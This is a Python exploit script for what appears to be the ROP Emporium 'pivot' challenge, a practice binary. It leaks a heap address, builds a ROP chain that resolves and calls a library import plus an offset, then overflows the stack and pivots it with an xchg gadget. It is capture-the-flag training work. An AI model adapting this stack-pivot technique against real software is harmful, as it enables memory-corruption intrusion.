import subprocess

proc = subprocess.Popen(['./pivot'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)

d = proc.stdout.read1().decode()
print(d)

# pull the shellcode address
shellcode_address = int(d[d.find("pivot:")+7:][:14], 16)

print(f'sudo gdb ./split --ex \'attach {proc.pid}\' --ex \'b *0x4009bd\'  --ex \'b *0x400638\' --ex \'layout asm\' --ex \'layout regs\' --ex \'b *0x400634\' --ex \'b *0x400628\' --ex \'handle SIGILL nostop print nopass\'')
input("t:")

def long(v):
    return v.to_bytes(length=8, byteorder='little')

def call_import(address, rva=0):
    # pop rax, ret
    chain = long(0x4009bb) 
    chain += long(address) 

    # MOV RAX, qword ptr [RAX], ret
    chain += long(0x4009c0) # read the import address

    if rva != 0:
        # pop rbp, ret
        chain += long(0x4007c8)
        chain += long(rva)

        # add rax, rbp : ret
        chain += long(0x4009c4)

    # jmp rax (call the import so libc sets up our plt table with the correct address)
    chain += long(0x4007c1)
    return chain


big_rop_chain = b''
big_rop_chain += call_import(0x601040, 0) # address of foothold import
big_rop_chain += call_import(0x601040, 279) # address of foothold import

# pad to 256 bytes
big_rop_chain += b'\x90' * (0x100 - len(big_rop_chain))

proc.stdin.write(big_rop_chain)
proc.stdin.flush()

data = proc.stdout.read1().decode()
print(data)

payload = b'A' * 40

# pop rax, ret
payload += long(0x4009bb)
payload += long(shellcode_address)

# set rsp to our new memory
# xchg rax, rsp, ret
payload += long(0x4009bd)

print(payload)

proc.stdin.write(payload)
proc.stdin.flush()

for line in proc.stdout:
    print(line.decode())

status = proc.wait()
proc.stdin.close()

print(status)

